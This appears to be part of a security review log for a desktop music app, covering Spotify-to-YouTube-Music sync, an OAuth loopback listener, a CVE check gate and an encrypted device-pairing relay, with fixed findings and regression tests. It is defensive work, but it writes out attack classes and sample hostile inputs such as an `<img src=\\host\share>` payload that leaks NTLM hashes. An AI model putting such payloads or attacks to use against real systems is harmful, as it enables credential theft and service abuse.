| A file in the picked export folder whose name is outside the ANSI code page (`path::string()` threw and crashed the app; 2026-12-04 review) | Names are matched as UTF-8 through `FsNoThrow` and the folder walk never throws (ADR-0234) | Fixed (test: `SpotifyExport.AFolderWithNonAnsiFileNamesImportsInsteadOfThrowing`) |
| Malicious JSON in an imported file (deeply nested arrays, huge strings, wrong types; parser DoS) | Folder read by name only (YourLibrary.json, Playlist*.json), not recursive, 64 files of 64 MB; `ParseJson` depth and size limits; every field type-checked and truncated (`CleanText` drops control characters), caps per list; nothing used as a path, URL or command | Mitigated (tests: malformed, depth, nested folder) |
| Injection through titles (Qt `Text` auto-detecting rich text: `<img src=\\host\share>` leaks NTLM hashes; markup in playlist names) | Every title from Spotify, YouTube Music or the export is shown with `Label`/`Toggle` (`Text.PlainText`); it is sent to YouTube Music only as playlist titles and search text through InnerTube JSON | Not exposed (QML test with `<img>` and `<script>` names) |
| Sync tools wiping a library after a failed or partial read (the classic mass-deletion bug of two-way sync) | Guard: more than 25 removals, more than 10% of a pair, or any removal while one side reads empty → waits for the user; snapshots of both sides before any removal; Undo; adds before removals; the setup preview needs an explicit "I understand N songs will be removed" | Mitigated (tests) |
| Account confusion (writing to the wrong YouTube Music account after a switch) | The job and the sync remember the account key and pause on another before any write | Mitigated (test) |
| Opening attacker-supplied URLs | ExternalUrlGuard allows exactly `accounts.spotify.com/authorize`, `developer.spotify.com/dashboard` and `www.spotify.com/account/privacy/`; the bridge re-checks the authorize URL | Mitigated (test) |
| Rate-limit abuse of the user's YouTube Music account (rule 6) | The migration's own slow bucket (about 1,000 calls an hour) on top of the account RateLimiter; one worker; five transient errors pause the job | Mitigated |
| Using the private web-player API with the user's cookie (User Guidelines: automated access, reverse-engineering; account suspension) | Not implemented (ADR-0191) | Not exposed |

**Dependencies:** none added. PKCE uses CNG (`BCryptGenRandom`, SHA-256 through `Hash::Sha256`), the listener Winsock (`ws2_32`, a system library), HTTP the existing libcurl `HttpClient`, JSON the existing nlohmann_json through `ParseJson`.

**Findings fixed during the pass:** `job.json`/`matches.json` were rewritten every 10 steps (quadratic in library size, 97 s for 1,500 songs in tests); now at most every 5 s. A reused curl handle could keep a custom PUT/DELETE verb for the next GET; `CURLOPT_CUSTOMREQUEST` is reset on every request (test: GET after DELETE over a real loopback socket).

**Open:** a local process that grabs port 43821 *before* a sign-in makes the sign-in fail (it can't receive a usable code: PKCE); the user can change `migration.spotify_port`. The live check against the real Spotify and YouTube Music accounts is for the user (`docs/engine/MIGRATION.md` "Live check").

### Own-code exploit review 2026-11-28: migration (ADR-0227)

**Scope:** the same code as the pass above (`engine/*/Migration`, `OAuthLoopback.cpp`, the `HttpClient` PUT/DELETE change, `MigrationBridge`, `MigratePage.qml`, `migration.*`), re-read line by line against how comparable software has actually been attacked. Web content was treated as data. Nothing touched a real Spotify or YouTube Music account: every test runs on `FakeSpotify`/`FakeYtm` and raw loopback sockets.

```mermaid
flowchart LR
    R1["Spotify read<br/>(cap, page limit,<br/>off-host next)"] -- partial --> X{"complete?"}
    R2["YTM library read<br/>(failed continuation)"] -- partial --> X
    A{"same YTM account<br/>and Spotify user<br/>as the setup?"}
    X -- no --> E["pair: error,<br/>nothing written"]
    X -- yes --> A
    A -- no --> P["paused,<br/>nothing written"]
    A -- yes --> G["planner + guard"]
```

**Findings, all fixed in this review:**

| # | Severity | What | Fix | Regression test |
|---|---|---|---|---|
| 1 | High (data loss) | **A partial read became removals.** `SpotifyClient::Paginate` stopped silently at the 20,000-song cap, the 1,000-page limit or a `next` link off the API host and returned success; `MusicApi::GetPlaylist` returns success with the tracks read so far when a continuation fails (token left set), and the synced library stores that copy. The sync diffed the partial list against the baseline, so every unread song looked removed. The guard only catches more than 25 removals or more than 10% of a pair of at least 20 songs, so e.g. a 205-song playlist whose last 5-song page failed, or a 19-song list, lost songs on the other service without a prompt. This is the classic two-way-sync failure: rclone bisync ships `--max-delete` and `--resync` for exactly this, and its forum has reports of bisync emptying a remote. | `Paginate` reports `OutComplete`; `GetSavedTracks(…, &bComplete)` and `SourcePlaylist::bItemsComplete`; `IYtmTarget::LikedSongsComplete()` and `IsWholePlaylist()` (no continuation left, count within 2 or 10%). `ReadSides` refuses an incomplete read on either side: the pair shows an error, nothing is written, the baseline stays, the next poll tries again. An owned playlist whose library copy is partial is read fresh once before giving up. | `SpotifyClient.AReadThatStopsEarlyIsReportedIncomplete`, `MigrationService.APartialSpotifyReadRemovesNothingFromYouTubeMusic`, `MigrationService.APartialYouTubeMusicReadRemovesNothingFromSpotify` |
| 2 | High (data loss) | **Sync ran against another Spotify account.** The sync remembered the YouTube Music account (ADR-0195) but not the Spotify user. After "Disconnect" and a sign-in with another Spotify account (or a sign-in in a browser where someone else is logged in to Spotify), the old baseline read as "every linked song removed on Spotify", and the new account's songs as additions: a small library was removed from YouTube Music and the other person's likes added, under the guard's limits. This is the account-confusion half of OAuth login CSRF: `state` stops an attacker's code, not the user's own sign-in to the wrong account. | `sync.json` stores `spotify_user_id` (set at Confirm, or when sync is switched on with none); `AccountProblemLocked()` pauses every pair ("This sync belongs to another Spotify account…") when the connected user differs. | `MigrationService.ASyncNeverRunsAgainstAnotherSpotifyAccount` (also across a restart) |
| 3 | Medium | **A held plan or Undo could be applied to another account.** `ResolvePending(apply)` and `UndoLastSync` read and wrote without the account check `Poll` has, so "Apply N changes" on a plan held back for account A, clicked after switching to account B, removed those songs from B. | Both now refuse with the account problem before reading. | `MigrationService.AHeldPlanIsNeverAppliedToAnotherAccount` |
| 4 | Low (DoS) | **Any web page could cancel the Spotify sign-in.** The listener gave up after 8 wrong-state requests, and a page open in the user's browser can send any number of `GET http://127.0.0.1:43821/callback` (image tags, `fetch` no-cors). Chrome 142+ asks before public sites reach loopback (Local Network Access), other browsers don't. | `MaxStrayRequests` defaults to 0 (never): wrong-state requests get their 400 and the wait goes on; only the 3-minute timeout ends it. | `OAuthLoopback.ManyForgedCallbacksCantCancelTheSignIn` |
| 5 | Low (DoS, hang) | **Slowloris on the listener.** The "5 s per request" was `SO_RCVTIMEO`, which restarts with every byte: a local client sending one byte every few seconds held the sequential listener for hours, past the 3-minute deadline and past Cancel, so the sign-in thread and app shutdown (which joins it) hung. | `ReadHead` polls with `select` against a wall-clock limit (5 s, never past the deadline) and the stop token. | `OAuthLoopback.ATricklingClientCantHoldTheListenerPastItsDeadline` (timeout and cancel) |

**Checked, not susceptible (with what was compared):**

- **Authorization-code interception and PKCE downgrade** (RFC 7636 motivation; RFC 9700 §2.1.1 and §4.8): the code is sent with an S256 challenge from a fresh 48-byte verifier on every sign-in, `code_challenge_method` is fixed, there is no plain fallback and no client secret. A squatter that wins the port receives a code it can't redeem.
- **Port squatting and hijack** (RFC 8252 §8.3, §7.3): `SO_EXCLUSIVEADDRUSE` on the literal `127.0.0.1`, bound *before* the browser opens (`ConnectSpotify` binds, then builds the URL); a taken port fails visibly. No `localhost` (hosts-file redirection, which Auth0's guidance on localhost callbacks warns about).
- **CSRF and code injection into the callback; weak state:** 32-byte state from `BCryptGenRandom`, constant-time compare, first occurrence of each parameter wins; an `error=` is honoured only with the right state.
- **Comparable CVEs in desktop apps' OAuth callback servers:** CVE-2026-13524 (cherry-studio: the MCP OAuth callback accepted a tampered `code`), CVE-2026-77272 (MCP Atlassian: reflected XSS in the callback, server bound to 0.0.0.0), CVE-2025-54382 / CVE-2025-6514 (Cherry Studio, mcp-remote: an OAuth URL from the server opened unchecked, leading to command execution), CVE-2020-15233 (ORY Fosite: loose loopback redirect matching). Ours: state-bound code, fixed pages that echo nothing under `default-src 'none'`, 127.0.0.1 only, and the browser opens one URL that the bridge parses strictly and allows only as `https://accounts.spotify.com/authorize` (no user info, port 443) through `QDesktopServices` under ExternalUrlGuard. No `ShellExecute` of a string we didn't build, and the client id is validated as 32 hex characters before it goes into the URL.
- **DNS rebinding against the localhost server:** a rebinding page can reach the listener but gets a fixed page, can't read the state, and the listener performs no action. The Host header is irrelevant to what it does.
- **HTTP request smuggling or header parsing on the listener:** only the request line is parsed, the method must be `GET`, the body is never read, every answer is `Connection: close` followed by closing the socket.
- **curl handle reuse leaking a verb or body** (the libcurl `CURLOPT_CUSTOMREQUEST` pitfall): `ReleaseHandle` calls `curl_easy_reset` before a handle goes back to the pool, and `PerformOnce` also clears `CUSTOMREQUEST`; `POST` and `HTTPGET` reset `NOBODY`. The existing GET-after-DELETE loopback test covers it.
- **Bearer token sent to another host:** `Call` refuses any URL not under `ApiBase + "/"`; redirects are off. A header-injection token would need Spotify's TLS-authenticated token endpoint to send one.
- **Token theft (infostealers, DPAPI misuse) and leaks:** the refresh token is sealed by `ApiKeyStore` (TPM over DPAPI), the access token is in memory only, request bodies, forms and parsed JSON are wiped, the logger gets method and host only (`DescribeForLog` drops the query), error messages never carry a response body, and the app writes no minidumps (no `MiniDumpWriteDump` anywhere in `engine/` or `app/`). Malware running as the user can still unseal it, as with `cookies.bin` (accepted, see AUTH.md).
- **JSON DoS from a hostile API or export** (deep nesting, huge strings, giant integers): `ParseJson` limits depth and size before nlohmann's iterative parser; integers are type-checked and clamped (an unsigned above `INT64_MAX` clamps to 0); strings go through `CleanText` with byte caps.
- **Zip Slip and path traversal in imported exports:** we don't unpack ZIPs (the user extracts the export); the importer reads a folder non-recursively by exact name (`YourLibrary.json`, `Playlist<1-4 digits>.json`), 64 files of 64 MB, and nothing from a file becomes a path, URL or command. The bridge accepts `file://` only and refuses UNC paths, so an export can't make Windows authenticate to a remote share.
- **Injection through titles into QML** (rich-text auto-detection, `<img src=\\host\share>` NTLM leaks): every design component that shows text (`Label`, `Toggle`, `Button`, `Select` and its delegates, `TextField`) sets `Text.PlainText`; `MigratePage.qml` has no raw `Text` and no `linkActivated`.
- **Rate limits and account flagging:** every YouTube Music call takes a slot from the migration's bucket (about 1,000 calls an hour) and then the account `RateLimiter`; one worker; five transient errors pause the job; sync polls at most every 5 minutes. A refused partial read makes no extra requests (it waits for the next poll). Spotify has its own limiter and honours `Retry-After` up to 120 s.

**Sources (read 2026-11-28, data only):** RFC 8252 (OAuth for native apps) §7.3, §8.3; RFC 9700 (OAuth 2.0 Security BCP) §2.1.1, §4.8; RFC 7636; Chrome Local Network Access (developer.chrome.com/blog/local-network-access, Chrome 142 permission prompt); Auth0, "Security risks of using localhost for callback URL"; CVE-2026-13524 (SentinelOne), CVE-2026-77272 (Corgea), CVE-2025-54382, CVE-2025-6514 (JFrog), CVE-2020-15233 / GHSA-rfq3-w54c-f9q5 (OSV); rclone bisync documentation (`--max-delete`, `--resync`) and forum report "Rclone bisync erases onedrive remote".

**Open, accepted:** a song that becomes unavailable on Spotify (the API returns `track: null`) drops out of the read and is removed on the other side like a user removal, within the guard's limits; a local process can still keep the listener busy with one 5-second connection after another until the timeout, which a process able to squat the port could do anyway.

### Dependency re-check and automated CVE gate (2026-11-28)

**Scope:** every pinned component and exact version in `docs/DEPENDENCIES.md`. That covers the vcpkg ports at baseline `2ab92b4e` (curl, nghttp2, zlib, brotli, sqlite3, nlohmann-json, valijson, miniaudio, webview2, wil, gtest) and the quickjs-ng overlay commit. It also covers Qt 6.12.1, the Jam server's npm lockfile, Node 26.13.1, Caddy 2.11.9, the Phase 11 images, Inno Setup 7.1.1, the dev WebView2 runtime, the GitHub Actions, and DXC, which was shipped but had no row until today. Sources: OSV.dev (package and release-commit queries), NVD (CVEs published 2026-11-20 to 11-28), GitHub advisories (per repo and reviewed), the vendors' pages, `npm audit` / `npm audit signatures`. Full table: DEPENDENCIES.md "Re-check 2026-11-28".

```mermaid
flowchart LR
    P["44 pins"] --> OSV["OSV.dev batch<br/>(42 queried)"]
    P --> V["vendor pages,<br/>NVD, GHSA"]
    OSV --> H1["1 match: CVE-2026-119586<br/>(SQLite CLI, not shipped)"]
    V --> H2["new since last audit:<br/>2 Qt CVEs (fixed in 6.12.1),<br/>Redis TLS fix (8.12 only),<br/>ws 8.23.1 (no advisory)"]
    H1 --> R["reviewed: allowlisted"]
    H2 --> R2["not affected / mitigated"]
```

**Findings:**

| Finding | Our exposure | Status |
|---|---|---|
| CVE-2026-119586: SQLite CLI `.recover` emits attacker dot-commands (through 3.54.1) | CLI only; we ship `sqlite3.dll` alone and never open user-supplied databases | Not affected (allowlisted) |
| CVE-2026-123706: Qt Quick VectorImage OOB write; CVE-2026-118968: Qt Multimedia WAV DoS (both published 2026-11-27) | Both fixed in 6.12.1, which we pin; neither module is in the dist folder | Not affected |
| Redis #16127: TLS session resumption not bound to listener and policy (security fix in 8.12 only) | 8.10.3 lacks it; one TLS listener per process, no cluster bus, TLS settings fixed at start, no `CONFIG` for the app user; Phase 11 stack only, not the AWS production nodes | Mitigated; take 8.10.4 when released |
| Caddy advisories of 2026-11-04 (five, ≤ 2.11.7) | We run 2.11.9 and use none of the directives | Not affected |
| ws 8.23.1 (2026-11-27), prom-client deprecated, Inno Setup 7.2.0-preview-1 | No advisories; hardening, a lifecycle notice, a pre-release | Watch, no change |
| DXC (`dxcompiler.dll`/`dxil.dll` 1.8.2502.11) shipped but undocumented | Microsoft-signed, from Windows SDK 10.0.26100; no known CVEs; compiles only our shaders | Documented, added to the lock file |
| Docs drift: the Phase 11 Redis row said "no TLS"; the Inno Setup "commit" was the tag object | Documentation only | Fixed |
| OSV lags GitHub repository advisories (ws GHSA-37g9, the Caddy 11-04 batch not indexed; npm audit misses GHSA-37g9 too) | The automated check would miss such advisories for days to weeks | Accepted: the milestone pass keeps the vendor-page check |

**Automation added:** `tools/cve-check.ps1` reads the pins from `vcpkg.json` and its baseline, the overlay portfiles, `docs/dependencies.lock.json` and `server/jam/package-lock.json`. Each pin is cross-checked against the file that sets it, so the list can't drift silently. The script sends one OSV `/v1/querybatch` (names, versions and commits only, validated before sending), runs `npm audit --omit=dev --json`, and fails on any advisory not reviewed in `docs/cve-allowlist.json` for that exact version. Nothing else goes over the network, and responses are treated as data: ids are pattern-checked and control characters stripped. `tools/package.ps1` runs it before the build (`-SkipCveCheck` to bypass), and the local CI runs it as the `cve` step. Tested: a clean run (exit 0), an emptied allowlist (exit 1), a stale lock entry and a stale image pin (exit 2), and a vulnerable `ws` 8.17.0 lockfile (npm audit and OSV both report it).

**Open, accepted:** no scanner for OS packages inside the images (Alpine apk), since one would need its own gate pass; HAProxy and the WebView2 runtime have no OSV coverage and stay manual checks.

### M10 Connect: Unrecorded Connect (pairing, relay, phone remote), pass (2026-11-28, plan 10.10.7, ADR-0200 to ADR-0205)

**Scope:** `server/jam/src/connect/` (the `/v1/connect/ws` gateway and the phone remote's static server), `server/jam/web/connect/` (the PWA), the three `connect_*` schemas, the Edge's Origin rule for Connect paths, and on the client `engine/*/Connect/`, `Crypto/X25519`, `Hash::HkdfSha256`, `JamIdentity::SignConnectHello`, `app/*/Bridge/ConnectBridge` and `app/qml/connect/`. Design: `docs/jam/CONNECT.md`.

```mermaid
flowchart LR
    A["Desk (in the group)"] -- "sealed boxes only" --> S["Jam server<br/>(blind relay)"]
    S -- "sealed boxes only" --> B["Laptop / phone"]
    M["attacker on the internet"] -. "guesses codes: per-IP and<br/>global limits, single use, 2 min" .-> S
    W["malicious web page"] -. "opens /v1/connect/ws: no ambient<br/>credentials, Origin refused" .-> S
    S -. "server or relay in the middle of a<br/>pairing: the check codes differ" .-> A
```

**How comparable features have been attacked, and where we stand:**

| Attack seen in the wild | Our exposure | Status |
|---|---|---|
| Spotify Connect ZeroConf `addUser`: device implementations accept credentials from anyone on the LAN, and one embedded implementation passed `userName` to a shell (command injection to a root telnet shell); long-running community reports of strangers taking over Connect playback ("Spotiamb", control across networks) | No LAN listener at all: the app accepts no connections. Membership needs the group token (from a 256-bit secret) plus a signed hello; nothing a device receives reaches a shell, a path or a URL handler; every field is schema-validated, text is plain | Not exposed |
| Chromecast "Rickmote" (2014): deauthenticate the device, it falls back to setup mode and obeys anyone nearby; DIALStranger (2019): DIAL devices trusted the local network | No setup or fallback mode trusts proximity; a device out of its group stays out (removed: 4003; retired: 4006); re-pairing needs a fresh code shown and approved on a member | Not exposed |
| CastHack (2019): cast devices reachable from the internet through router UPnP | Nothing listens on the client; the server only relays sealed boxes between members | Not exposed |
| Short pairing codes brute-forced: Vizio TVs CVE-2021-27943 (4 digits), Nest Cam IQ Weave PASE CVE-2019-5035 (no lockout), droidclaw CVE-2026-10216 (no throttling), and a 2026 report of a 6-digit pairing limiter keyed on a spoofable `X-Forwarded-For` | 40-bit codes, single use (burned on the first redeem), 2-minute life, at most 3 per group; typed codes limited per IP (5 burst, 1 per 10 s) and server-wide (60 burst, 2 per s) before lookup. The per-IP key is the TCP peer, or with `JAM_TRUST_PROXY=1` the last `X-Forwarded-For` entry, which Caddy writes itself (it replaces the client's header), so it can't be spoofed. Test: `pairing brute force: per-IP and server-wide limits` | Not exposed |
| Pairing relayed by a man in the middle (the server, or whoever saw the code) | Committed X25519: the new device commits to its key before it sees the inviter's; both derive a 6-digit check code from the transcript; the user compares and approves on the member device. One 1-in-10^6 guess per code, and the guess burns it. Tests: `pairing math: a substituted key changes the check code`, `ConnectPairing.ARelayInTheMiddleIsCaught` | Not exposed |
| Cross-site WebSocket hijacking (CWE-1385; Mailpit CVE-2026-22689, Traccar): a page opens the socket with the victim's cookies | Connect paths carry no cookies or other ambient credentials: the token travels inside `hello`, so a hijacked socket has nothing to act as. Defence in depth: Origin must be absent (native), allowlisted, or exactly `JAM_CONNECT_ORIGIN` (exact match, not the substring pitfall CWE-1385 describes). Test: `Origin: other sites are refused` | Not exposed |
| Tokens or codes leaking through URLs (Referer, logs, history) | Group tokens are never in a URL; the QR carries the code in the fragment (never sent to a server), read once and erased with `history.replaceState`; `Referrer-Policy: no-referrer`; the server logs pair ids, never codes or tokens; the engine logs neither | Not exposed |
| Replay of captured messages by the relay | Every box is AES-GCM with AAD binding group, sender (server-stamped) and recipient; plaintexts carry boot id, counter and server time, checked per sender; boot ids a sender left behind are refused. Tests: `ConnectReplay.CountersBootsAndClock`, the AAD tests on both sides | Not exposed |
| XSS in a remote-control page turning into account takeover | Strict CSP (no inline script or style, `default-src 'none'`), all text through `textContent`, artwork only from YouTube's image hosts; the page holds no YouTube credential | Not exposed |
| Clickjacking the remote | `frame-ancestors 'none'`, `X-Frame-Options: DENY` | Not exposed |
| A removed or stolen device staying in | `remove_device` cuts it off and denylists its key; the group moves to a new secret and the old group id is retired for 30 days | Not exposed (devices offline during a removal must pair again) |
| Relay flooding, memory exhaustion | Frames capped at 64 KiB, relay 60 burst / 20 per s per socket, 10 devices per group, 10,000 groups, the Jam's per-IP socket cap; groups live in memory only | Not exposed |

**Review findings, fixed during the pass:**

- The replay guard accepted a sender's *old* boot id again after it restarted, so a relay could replay that boot's last minute: the engine and the phone now refuse a boot the sender moved on from.
- Unlike the Jam's, track artwork in boxes isn't checked by the (blind) server: senders drop and receivers strip any thumbnail outside `*.ytimg.com`, `*.ggpht.com`, `*.googleusercontent.com`.
- A device that had just handed off, or paused for a higher claim, could still see its player "playing" for a moment and claim the authority back: claims are held back 1.5 s after either.

**Open, accepted:**

- The phone remote lives on the server's origin (`https://<IP>`). If an Elastic IP were released and re-issued, the new holder's pages would share that origin and could read the phone's stored group token. Same rule as ADR-0190: never release the IPs while builds that contain them are in use; a domain name is the long-term fix. The desktop app is unaffected (it pins the server key).
- The server sees who is online, when, and message sizes (metadata), not content.
- Malware running as the user can read `connect-group.bin` through DPAPI, the same accepted risk as the cookies and `jam-key.bin`.

**Left for the milestone merge:** `/security-review` and the CVE re-check of every pinned dependency (no dependency was added: X25519, HKDF and the QR encoder are our own).

Sources: [Spotify ZeroConf API](https://developer.spotify.com/documentation/commercial-hardware/implementation/guides/zeroconf), [ZeroConf addUser injection write-up](https://gist.github.com/jezzaaa/38c752d0a129576b2cc523ce6325050f), [Spotiamb thread](https://community.spotify.com/t5/Accounts/Spotify-Connect-Exploit-Spotiamb-0-2-1-hijacks-user-accounts-to/td-p/3634564), [Rickmote](https://9to5google.com/2014/07/21/chromecast-vulnerability-to-hijacking-demonstrated-by-rickroll/), [CastHack](https://www.eweek.com/security/casthack-exposes-google-chromecast-device-users-to-risk/), [DIALStranger](https://scmagazine.com/news/netflix-bug-that-opened-smart-tvs-to-attacks-is-detailed-4-years-later), [CWE-1385](https://cwe.mitre.org/data/definitions/1385.html), [PortSwigger on CSWSH](https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking), [CVE-2026-10216](https://nvd.nist.gov/vuln/detail/CVE-2026-10216), [CVE-2021-27943](https://avd.aquasec.com/nvd/2021/cve-2021-27943), [CVE-2019-5035](https://avd.aquasec.com/nvd/2019/cve-2019-5035).

### Own-code exploit review 2026-11-28: Connect and Jam server

**Scope:** our own code only, checked against how comparable software has been attacked: `server/jam/src/connect/`, `server/jam/web/connect/` (phone PWA), the server changes in `65bcda7..e1e8172 -- server protocol` (config, Edge Origin rule, schemas, validator), `engine/*/Connect/`, `Crypto/X25519`, `Hash::HkdfSha256`, `QrCode`, `JamIdentity::SignConnectHello`, `Jam/JamServerAuth` (the ADR-0190 server proof), and the Connect bridge and QML. Every attack below that could be run was run, with real sockets or real crypto (`server/jam/test/connect/attacks.test.ts`, `tests/engine/Connect/ConnectTests.cpp`).

```mermaid
flowchart LR
    X["attacker with any random token<br/>(a group of its own)"] -- "remove_device x 1000s<br/>(fixed: capped at 32)" --> S["Connect gateway"]
    X -- "64 KiB broadcast to 9 own sockets<br/>(fixed: bytes x recipients budget)" --> S
    S -- "forged device_offline, then a replayed<br/>command box (fixed: counters kept)" --> D["member device"]
    G["guessers, spoofed X-Forwarded-For,<br/>foreign Origins, ping/fragment floods"] -. "refused (tests)" .-> S
```

**Findings, all fixed on this branch (ADR-0230):**

| # | Severity | What | Fix | Regression test |
|---|---|---|---|---|
| 1 | Medium (DoS, unauthenticated) | Any random group token makes a group, and `remove_device` added any made-up id to the group's denylist with no bound. From one address (20 sockets x 30 frames/s, about 100 B per entry) that is roughly 200 MB an hour, past the container's 256 MB limit, which takes down both the Jam and Connect. The earlier pass's "memory exhaustion: not exposed" missed it. | At most 32 removed ids per group (`connectMaxDeniedPerGroup`), oldest first out. The denylist only bridges the moment until the remover's rekey and retire. | `denylist flood: remove_device with made-up ids cannot grow server memory without bound` (2000 removals: 2000 entries before the fix, 32 after) |
| 2 | Low to medium (bandwidth amplification, cost) | Relays were budgeted per frame. A broadcast of a 64 KiB box to 9 devices cost one token: at 20 per s that is about 11.5 MB/s of egress per attacker socket for 1.3 MB/s in, a ninefold amplifier on paid AWS egress and the t3.micro's network credits. | A per-socket byte budget charged with box size x recipients (`connectRelayBytesBucket`, 1 MiB burst, 256 KiB/s); over it the relay gets `error rate_limited` "too much data". Legitimate peaks (presence about 2 KB x 9 every 5 s, a 100-track transfer to one device) stay far below it. | `relay amplification: broadcasts are budgeted by delivered bytes, not just by frames` (fails with the budget lifted) |
| 3 | Low (replay by a hostile relay) | The engine dropped a sender's replay counters on `device_offline`, which the server sends. A malicious or compromised relay could forge `device_offline` for A, then deliver A's boxes of the last 60 s a second time (pause, skip, `queue_remove`, `play_here`...). The earlier pass listed relay replay as not exposed. The phone was not affected (it never forgot). | `ConnectReplayGuard::Forget` removed. `Prune(now)` drops only senders silent for 3 minutes (3x the clock window, after which every message they sent fails the clock check anyway), and `device_offline` calls that. | `ConnectReplay.AForgedOfflineDoesNotReopenReplays` |

**Threats checked and not susceptible (with how we know):**

| Attack in the wild | Why we're not susceptible | Evidence |
|---|---|---|
| Unauthenticated control of a casting or Connect receiver on the LAN or through UPnP: Chromecast DIAL port 8008 and CastHack, AirPlay AirBorne (CVE-2025-24271 commands without pairing, CVE-2025-24252/24132 RCE in the receiver), Spotify ZeroConf `addUser` | No device listens on any port. Everything goes through the server as sealed boxes from verified group members, and every frame and box is schema-checked before use | Code review; `connect.test.ts` membership tests |
| Pairing-code brute force against rate limits keyed on a spoofable `X-Forwarded-For` (the leftmost entry) | `JAM_TRUST_PROXY=1` is set only behind Caddy, which replaces the header, and we read the **last** entry. The Jam container is only on an internal Docker network, so nothing reaches it except through Caddy. Without the flag the header is ignored. A server-wide limit sits on top (distributed guessing), and one pairing socket can redeem only one code | `X-Forwarded-For spoofing: rotating the header does not reset the per-IP pairing limit` (both trust settings), `distributed code guessing`, `more guesses per socket` |
| Cross-site WebSocket hijacking, including `Origin: null` and look-alike origins (CWE-1385's substring pitfall) | Exact match against `JAM_CONNECT_ORIGIN`, and Connect paths carry no cookies anyway. The host-based fallback (only when `JAM_CONNECT_ORIGIN` is unset, in local runs) could be passed by DNS rebinding, but there is nothing to hijack and production always sets the origin | `cross-site WebSocket hijacking: a foreign or opaque ("null") Origin is refused before the upgrade` |
| `ws` DoS: CVE-2024-37890 (too many headers crash the server), fragment floods, ping floods from a client that never reads | `ws` 8.23.0 (fixed in 8.17.1); `maxFragments: 64`, `maxPendingAutoPongs: 8`, `maxPayload` 64 KiB, the per-socket frame bucket, a 10 s handshake timeout, and Caddy's 10 s header timeout in front | `fragment flood (ws DoS)`, `ping flood from a client that never reads` (raw frames) |
| Bluetooth "Method Confusion" (S&P 2021): a man in the middle makes one side compare a number and the other type it | There is one method only: the new device never types the check code, it only shows it, and the user approves on the member device. The 6-digit code is derived after the joiner's commitment, so a relay gets one 1-in-10^6 guess, and the guess burns the code | `ConnectPairing.ARelayInTheMiddleIsCaught`, `pairing math` |
| Hand-written X25519 bugs: missing clamping, low-order inputs and the all-zero secret (lack of contributory behaviour: Mbed TLS Everest CVE-2026-54434, hpke-rs RUSTSEC-2026-0072; Go rejects low-order points), top-bit and non-canonical u, carry slips, secret-dependent branches | Clamping as in RFC 7748; the top bit is masked; the arithmetic is correct for non-canonical u; an all-zero result is refused in `SharedSecret` (engine) and `sharedSecret` (phone, where WebCrypto also refuses it); the ladder uses masked swaps only, with no secret-dependent branch or index | New: `X25519PassesTheRfc7748SecondAndIteratedVectors` (1 and 1000 iterations), `X25519ClampsTheScalarAndReadsUAsTheRfcSays`, `X25519RefusesEveryLowOrderPoint` (14 inputs, both pairing sides; Node's OpenSSL refuses the same 14), `X25519TimeDoesNotDependOnTheScalar` (sparse and dense scalar medians within 25%, about 2.8 ms each in Debug, stable over 10 repeats); JS: `low-order X25519 keys (the remote's crypto)` |
| HKDF misuse (salt and info confusion, one key for two purposes) | Token and box key share an empty salt but have distinct info strings. The server sees only the token, which reveals nothing about the box key. The pairing key and check code use the transcript hash as salt and distinct info. RFC 5869 case 3 (empty salt and info, the path we use) is now pinned | `HkdfMatchesRfc5869` (cases 1 and 3, length limit) |
| AES-GCM nonce reuse (Böck et al., "Nonce-Disrespecting Adversaries", WOOT 2016; Joux's forbidden attack) | A fresh 96-bit random nonce per box. A group sends a few messages per second, nowhere near the 2^32 random-nonce limit per key, and the key rotates on every removal. A pairing key seals only two messages | Code review |
| Replay and reflection in pairing and in the group | Pairing boxes use distinct AADs for info and grant, so neither can be reflected as the other. The group AAD binds group, server-stamped sender and recipient (or `*`), so a box can't be replayed as from or to someone else. Counters, boot ids and the clock as before, now kept across a forged offline (finding 3) | Existing AAD tests; finding 3 |
| Signing-oracle abuse of the server proof, and channel-binding downgrade (the triple-handshake class: bindings that one party controls, or that are skipped when the TLS value is missing) | The server signs only under its own prefix with a context (`rest`, `ws`, `connect`), server id and session, so a proof can't be used anywhere else. The app refuses a proof when it can't read its own certificate hash, and for the built-in servers also when the list is empty (`bRequireChannelBinding`), so neither side can drop the binding. The binding is the hash of the server's leaf certificate, which a relaying party can't present. Client hello signatures are domain-separated from the Jam's | `JamServerAuth` tests, `server identity: the Connect socket proves the key`, `HelloSignatureIsDomainSeparatedFromTheJams` |
| Quishing and device-linking lures (GhostPairing on WhatsApp, the 2025 Signal linked-device QR campaigns) | The QR is shown by our app and only fills in the code: the phone needs a tap to pair, a link can't start a pairing by itself, and no secret is in it. A lure can at most make a victim join the attacker's group, which hands the attacker nothing of the victim's account (each device streams with its own session). To add the attacker to the victim's group, the victim must read out a code and approve "Let it in?" against a check code | Code review of `app.js` `main()` and `PairingView.qml` |
| CSP bypasses (same-origin JSONP, `unsafe-inline`, missing `base-uri` or `object-src`, service-worker registration) | `script-src 'self'` with no JSONP or upload on the origin: every other response is JSON with `nosniff`, which browsers refuse to run as script. `base-uri 'none'`, `object-src 'none'`, `form-action 'none'`, nothing inline. No service worker exists, and none can be registered without a same-origin script | Code review; `the phone remote: a fixed file list` |
| Token theft from browser storage by XSS | No XSS sink (all text through `textContent`, strict CSP), and the box key is a non-extractable `CryptoKey` | Code review |
| Rich text in QML from another device's name (an `<img>` fetching a UNC path) | Every Connect label is a `Label` (`Text.PlainText`), and artwork URLs are allowlisted before they reach QML | Code review |

**Accepted (low, documented):**

- Retired group ids are capped at 100,000, oldest first out. A botnet that creates and retires that many groups could push a real retired id out early, letting a removed device that kept the old secret meet, in the old group, a device that was offline during the removal. It needs both the botnet and the removed device, and the 30-day refusal is defence in depth on top of the rekey.
- A desktop joiner adopts the group it is granted without a second confirmation (the user typed the code). Joining an attacker's group shows the attacker what this device plays and lets it control playback, but gives it nothing of the account.
- As before, the phone remote shares the server's IP origin (ADR-0190's Elastic IP rule applies).

**Redeploy needed:** findings 1 and 2 change the server, so both AWS nodes need the new image (JAM_OPERATIONS.md, "Updating the server"). Finding 3 ships with the app. No Engine API bump.

**Tests:** server 152 (138 pass, 14 skipped: the Redis and Postgres topologies), typecheck clean; engine unit tests 691 pass, 5 skipped, 0 fail (5 new), Connect end-to-end against a local server 6 of 6, no new warnings at /W4.

